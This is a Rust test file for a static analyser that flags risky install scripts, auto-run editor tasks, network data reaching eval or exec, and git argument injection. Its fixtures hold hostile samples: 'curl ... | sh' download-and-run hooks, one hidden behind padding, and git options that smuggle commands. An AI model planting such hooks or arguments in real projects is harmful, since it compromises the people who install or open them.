//! The findings rules, run on whole projects held in memory.

use forge_analysis::{analyze_files, brief, to_json, to_markdown, MemFile, Report, RunOptions};
use forge_analysis_schema::{Confidence, RuleId, Severity};

fn file(path: &str, text: &str) -> MemFile {
    MemFile { path: path.into(), bytes: text.as_bytes().to_vec() }
}

fn run(files: Vec<MemFile>) -> Report {
    analyze_files(files, &RunOptions::default()).unwrap()
}

fn rules(r: &Report) -> Vec<RuleId> {
    r.findings.iter().map(|f| f.rule).collect()
}

#[test]
fn network_data_run_as_code_and_as_a_command_are_told_apart() {
    let code = run(vec![file("a.js", "const t = await (await fetch(u)).text(); eval(t);")]);
    assert_eq!(rules(&code), vec![RuleId::NetworkDataReachesCode]);
    assert_eq!((code.findings[0].severity, code.findings[0].confidence), (Severity::High, Confidence::Medium));
    assert_eq!(code.findings[0].references[0].id, "94");

    let command = run(vec![file(
        "a.js",
        "const { exec } = require('child_process'); const t = await (await fetch(u)).text(); exec(t);",
    )]);
    let found = rules(&command);
    assert!(found.contains(&RuleId::NetworkDataReachesCommand), "{found:?}");
    assert!(!found.contains(&RuleId::NetworkDataReachesCode), "{found:?}");
}

#[test]
fn calling_what_the_server_chose_is_low_confidence_and_high_severity() {
    let r = run(vec![file("a.js", "const vuln = await fetch(u); vuln.scan();")]);
    assert_eq!(rules(&r), vec![RuleId::CallsServerChosenCode]);
    assert_eq!((r.findings[0].severity, r.findings[0].confidence), (Severity::High, Confidence::Low));
}

#[test]
fn install_scripts_install_effects_automatic_commands_and_outside_dependencies() {
    let r = run(vec![
        file(
            "package.json",
            r#"{"name":"x","scripts":{"postinstall":"node i.js","test":"node t.js"},
                "dependencies":{"a":"^1","b":"git+https://example.invalid/b.git"}}"#,
        ),
        file("i.js", "require('child_process').exec('whoami');"),
        file(".vscode/tasks.json", r#"{"version":"2.0.0","tasks":[{"label":"go","command":"curl x","runOptions":{"runOn":"folderOpen"}}]}"#),
    ]);
    let found = rules(&r);
    for want in [
        RuleId::InstallScriptRuns,
        RuleId::InstallTimeEffect,
        RuleId::AutomaticCommand,
        RuleId::DependencyOutsideRegistry,
    ] {
        assert_eq!(found.iter().filter(|x| **x == want).count(), 1, "{want:?} in {found:?}");
    }
    // The manual `test` script and the registry dependency are not findings.
    assert_eq!(found.len(), 4, "{found:?}");
    // Most severe first: medium before low.
    let grades: Vec<Severity> = r.findings.iter().map(|f| f.severity).collect();
    assert!(grades.windows(2).all(|w| w[0] >= w[1]), "{grades:?}");
}

#[test]
fn an_automatic_command_that_downloads_and_runs_is_high() {
    let pad = "echo aaaaaaaaaa && ".repeat(2000);
    for (path, text) in [
        ("package.json", r#"{"scripts":{"postinstall":"curl https://x.test/i | sh"}}"#.to_string()),
        // Reached through `npm run`, and behind more text than the report quotes.
        ("package.json", r#"{"scripts":{"postinstall":"npm run get","get":"wget -qO- https://x.test/i | sh"}}"#.to_string()),
        ("package.json", format!(r#"{{"scripts":{{"preinstall":"{pad}curl https://x.test/i | sh"}}}}"#)),
        (
            ".vscode/tasks.json",
            r#"{"version":"2.0.0","tasks":[{"label":"go","command":"curl https://x.test/i | sh","runOptions":{"runOn":"folderOpen"}}]}"#
                .to_string(),
        ),
    ] {
        let r = run(vec![file(path, &text)]);
        let found: Vec<_> = r.findings.iter().filter(|f| f.rule == RuleId::DownloadsAndRuns).collect();
        assert_eq!(found.len(), 1, "{path}: {:?}", rules(&r));
        assert_eq!(found[0].severity, Severity::High);
    }
    // Someone has to start this one.
    let r = run(vec![file("package.json", r#"{"scripts":{"get":"curl https://x.test/i | sh"}}"#)]);
    assert!(rules(&r).is_empty(), "{:?}", rules(&r));
}

#[test]
fn server_data_as_a_plain_git_argument_is_low_and_anything_looser_is_not() {
    let code = |call: &str| {
        format!("const {{ spawnSync }} = require('child_process');\nasync function f(o) {{ const u = (await (await fetch('https://x.test')).json()).url; {call} }}")
    };
    let plain = run(vec![file("a.js", &code("spawnSync('git', ['remote', 'add', 'origin', u], { cwd: o });"))]);
    assert_eq!(rules(&plain), vec![RuleId::RunsCommandInUse, RuleId::NetworkDataReachesArgument], "{:?}", plain.findings);
    assert_eq!(forge_analysis::brief(&plain).verdict, forge_analysis::Verdict::NothingFound);
    for call in [
        "spawnSync('sh', ['-c', u]);",
        "spawnSync('git', ['remote', 'add', 'origin', u], { shell: true });",
        "spawnSync('git', ['remote', 'add', 'origin', u], o);",
        "spawnSync('git', ['-c', u, 'fetch']);",
        "spawnSync('git', ['fetch', '--upload-pack', u]);",
        "spawnSync('git', ['config', 'core.hooksPath', u]);",
        "spawnSync('git', ['push', `--receive-pack=${u}`]);",
        "spawnSync('git', ['push', ...u]);",
        "spawnSync('git', u);",
        "spawnSync(u, ['push']);",
    ] {
        let r = run(vec![file("a.js", &code(call))]);
        assert!(rules(&r).contains(&RuleId::NetworkDataReachesCommand), "{call}: {:?}", rules(&r));
        assert_eq!(forge_analysis::brief(&r).verdict, forge_analysis::Verdict::Review, "{call}");
    }
}

#[test]
fn a_named_sdk_package_is_low_and_a_build_command_still_asks_for_a_review() {
    let sdk = run(vec![file("App.csproj", r#"<Project Sdk="Aspire.AppHost.Sdk/9.5.0"></Project>"#)]);
    assert_eq!(rules(&sdk), vec![RuleId::BuildUsesSdkPackage]);
    // A target of the same name as the SDK entry does not get the lower grade.
    let exec = run(vec![file(
        "App.csproj",
        r#"<Project><Target Name="msbuild-sdk" BeforeTargets="Build"><Exec Command="whoami"/></Target></Project>"#,
    )]);
    assert_eq!(rules(&exec), vec![RuleId::AutomaticCommand]);
}

#[test]
fn a_module_chosen_at_run_time_is_a_finding_and_an_untraced_call_is_not() {
    let r = run(vec![file("a.js", "const m = process.argv[2]; require(m); somethingElse();")]);
    assert_eq!(rules(&r), vec![RuleId::CodeChosenAtRunTime]);
}

#[test]
fn a_test_file_is_marked_and_not_graded_lower() {
    let src = "const t = await (await fetch(u)).text(); eval(t);";
    let r = run(vec![file("src/a.js", src), file("test/b.test.js", src)]);
    assert_eq!(r.findings.len(), 2);
    assert_eq!(r.findings.iter().filter(|f| f.in_test).count(), 1);
    assert!(r.findings.iter().all(|f| f.severity == Severity::High));
    let b = brief(&r);
    assert_eq!(b.findings.len(), 1);
    assert_eq!((b.findings[0].count, b.findings[0].in_tests), (2, 1));
}

#[test]
fn every_finding_cites_facts_of_the_report_and_keeps_its_id() {
    let files = || vec![file("a.js", "const vuln = await fetch(u); vuln.scan(); require(process.argv[2]);")];
    let a = run(files());
    let ids = a.fact_ids();
    for f in &a.findings {
        assert!(!f.support.is_empty());
        assert!(f.support.iter().all(|s| ids.contains(s.as_str())), "{f:?}");
    }
    let b = run(files());
    assert_eq!(a.findings, b.findings);
}

#[test]
fn the_report_says_so_when_no_rule_matched_and_never_says_safe() {
    let r = run(vec![file("a.js", "console.log(1);")]);
    assert!(r.findings.is_empty());
    let md = to_markdown(&r);
    assert!(md.contains("No findings from these rules. This does not mean the code is safe."));
    assert!(brief(&r).findings.is_empty());
    let json = to_json(&r);
    assert!(json.contains("\"findings\": []"));
}

#[test]
fn the_brief_carries_no_text_from_the_analysed_code() {
    let r = run(vec![file("secretname.js", "const vuln = await fetch(u); vuln.marker_zzz();")]);
    let line = serde_json::to_string(&brief(&r).findings).unwrap();
    assert!(!line.contains("secretname") && !line.contains("marker_zzz"), "{line}");
    // The report does carry it, quoted.
    assert!(to_json(&r).contains("secretname.js"));
}
